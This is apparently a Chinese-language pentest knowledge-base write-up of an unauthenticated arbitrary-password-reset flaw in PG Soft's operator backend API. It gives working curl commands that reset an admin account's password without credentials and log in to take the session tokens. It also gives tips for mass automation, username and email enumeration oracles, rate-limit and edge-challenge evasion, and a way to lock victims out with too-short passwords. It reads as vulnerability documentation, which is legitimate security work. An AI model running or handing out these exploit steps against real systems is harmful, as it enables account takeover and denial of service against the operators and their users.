# PG Soft 运营商后台 /web-api/login/resetPassword —— 未认证任意账号改密（ATO）

## 一、目标形态

- 后台 API 域：`https://<API_HOST>`（运营商 operator backend，上游 `login.backend-team`）
- 改密接口：`POST /web-api/login/resetPassword`
- Content-Type：`application/x-www-form-urlencoded`
- 字段（后端实际契约）：

| 字段 | 含义 | 实测是否被校验 |
|---|---|---|
| `r` | 用户名（target account） | 必须为已存在用户 |
| `m` | 邮箱 | **不校验**（不校验是否属于该账号、甚至是否注册过） |
| `si` | subsite id（运营商子站号） | 必须为目标账号所在的有效子站 |
| `pw` | 旧口令 | **不校验**（填错照样成功） |
| `pw2` | 新口令 | 被写入 |

- 注意与登录接口的返回码体系一致（`c` 字段），不要用 HTTP 状态码判定。

## 二、根因

服务端把「改密」做成了「按用户名 + subsite 直接写新密码」：

1. 无会话校验 —— 请求头不带任何 Cookie / ot / ops 即可成功；
2. 无旧口令校验 —— `pw` 随便填；
3. 无邮箱归属校验 —— `m` 可以是任意未注册邮箱（即「凭邮箱找回」这条链本该存在的身份凭据完全缺失，接口实际退化成匿名改密）。

只有「用户名是否存在」与「用户名是否属于该 subsite」两条被校验，因此该接口同时是**账号存在性 oracle**。

## 三、判据表

| resetPassword 响应 | 含义 |
|---|---|
| `{"d":"Password successfully reset.","c":"00"}` | 改密成功，`pw2` 已成为该账号新口令 |
| `{"d":"Failed to reset password","c":"00"}` | 用户名不存在 / 不属于该 si / si 缺失或错误 |

> 注意：失败分支的 `c` 也是 `00`，**不能**用 `c=="00"` 判成功，必须看 `d` 字符串。

## 四、复现（三步，全程零凭据）

### 步骤 1：未认证重置目标账号口令

```bash
API=https://<API_HOST>
curl -sk --noproxy '*' -i -X POST "$API/web-api/login/resetPassword" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'r=admin&m=nobody@example.invalid&si=1&pw=definitely-wrong-old&pw2=<NEWPASS>'
```

期望：

```http
HTTP/1.1 200
{"d":"Password successfully reset.","c":"00","m":null,"tid":null}
```

要点（每一条都是成立的必要证据）：
- 请求里没有任何 Cookie / ot / ops / Authorization —— 未认证；
- `pw=definitely-wrong-old` 是**故意填错的旧口令**，仍成功 ⇒ 旧口令未校验；
- `m=nobody@example.invalid` 是一个**未注册**邮箱（可先用 forgetPassword 的 `e` 参数确认它返回 "Unregistered email."）⇒ 邮箱归属未校验。

### 步骤 2：用新口令登录，证明改密真实生效

```bash
curl -sk --noproxy '*' -i -X POST "$API/web-api/login/login" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'u=admin&p=<NEWPASS>&si=1'
```

期望：

```http
HTTP/1.1 200
{"d":{"ot":"<OT>","ops":"<OPS>","rup":false},"c":"00"}
```

`ot`/`ops` 即后台会话票据，可继续调 `/web-api/*` 后台业务与管理接口（账号接管完成）。重放登录仍返回 `c=00`（`ops` 每次新发），不是一次性假象。

> 只看到步骤 1 的 "Password successfully reset." 还不能收工，必须做步骤 2 —— 有前端/网关会回显成功文案但未真正落库。

### 步骤 3：差分对照（证明成功分支确实命中了目标账号记录）

```bash
# 3a 不存在的用户名 → 失败
curl -sk --noproxy '*' -X POST "$API/web-api/login/resetPassword" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'r=zzznouser9&m=nobody-xyz-123@example.invalid&si=1&pw=definitely-wrong-old&pw2=Zx99887766'
# → {"d":"Failed to reset password","c":"00"}

# 3b 用户名对但 si 不对（目标未注册该子站）→ 失败
curl -sk --noproxy '*' -X POST "$API/web-api/login/resetPassword" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'r=admin&m=x@example.invalid&si=2&pw=w&pw2=Zx99887766'
# → {"d":"Failed to reset password","c":"00"}

# 3c 去掉 si → 失败
curl -sk --noproxy '*' -X POST "$API/web-api/login/resetPassword" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'r=admin&m=x@example.invalid&pw=w&pw2=Zx99887766'
# → {"d":"Failed to reset password","c":"00"}
```

三条负控一起成立，才能排除「接口对任何输入都回成功」的假阳性。

## 五、批量/自动化要点

- `si` 必须先定：从目标前端 bundle 的登录/改密调用里取 subsite id，或按登录接口的 `604`(存在) / `403`(该 si 无此账号) 二分确定每个候选账号所在 si。
- 用户名存在性 oracle：对同一 `si` 遍历候选名，`resetPassword` 回 "Password successfully reset." = 存在（注意这一步会**真的改掉**该账号口令，属破坏性操作；只读枚举请改用 forgetPassword 的 `e` 或登录接口的 `604/403`）。
- 限速：本例边缘防护约 1 req/s 量级，实测 3 req/s 稳定通过，建议 ≥0.4s/请求并做失败重试。

## 六、附带发现（同接口面，价值不等）

1. **可设置超短新口令**：`pw2` 允许 <6 位。登录侧对 <6 位 `c=700` 拦截，因此把受害者口令改成 4 位等会使其**无法登录**（账号锁死/可用性打击），做 PoC 时务必自己记下设置的值并复原。
2. **forgetPassword 的 `e` 参数是邮箱注册状态 oracle**：
   - `POST /web-api/login/forgetPassword` 体 `e=<email>&si=<si>` → `c=402` + "Unregistered email."（未注册）
   - `e` 为空 → `c=201` + "Email not exists."
   可用来批量探测运营人员邮箱是否注册，与本案的「m 随便填」形成对照证据。
3. **前后端契约错位**：前端 Nuxt chunk 中 resetpassword 调用体为 `{r,m,si,p1,p2}`、forgetpassword 为 `{e,si,t}`，而后端实际要求 `pw/pw2`。抓前端 JS 时不要照抄字段名，以后端回显为准（字段名错会直接 Failed）。
4. 前端默认 `otk=abcd` 不被 lobby 侧接受，静态 ot 需从 lobby 配置接口取（另见 kb#1258）。

## 七、失败时的常见原因

| 现象 | 原因 |
|---|---|
| 全部 `Failed to reset password` | `si` 不对 / 用户名不属于该 subsite / 缺 `si` |
| HTTP 200 但 body 是 HTML 或空 | 打到代理页、镜像或错误 Host/SNI —— 先确认直连（`--noproxy '*'` / `trust_env=False`） |
| 步骤 1 成功、步骤 2 登录失败 | 新口令被策略拒绝（<6 位）或被网关缓存；换 ≥8 位混合口令重试 |
| 429 / 5xx 突发 | 边缘限速（alicfw 一类），降到 ≥0.4~1s/请求，必要时做离线挑战解算 |

## 八、脱敏说明

实测中设置的 admin / test 新口令、以及签发的 `ot`/`ops` 已替换为 `<REDACTED>` / `<NEWPASS>`。复现时自行设定新口令，并在验证结束后按原口令复原或交由客户处置。

## 九、关联

- 同目标同后端登录接口（弱口令 / 无锁定 / 604-403 存在性差分）：kb#1180
- 同生态 game-api 静态 ot 读取游戏配置：kb#1258
- 同生态玩家侧 otk 重放（verifyOperatorPlayerSession）：kb#1151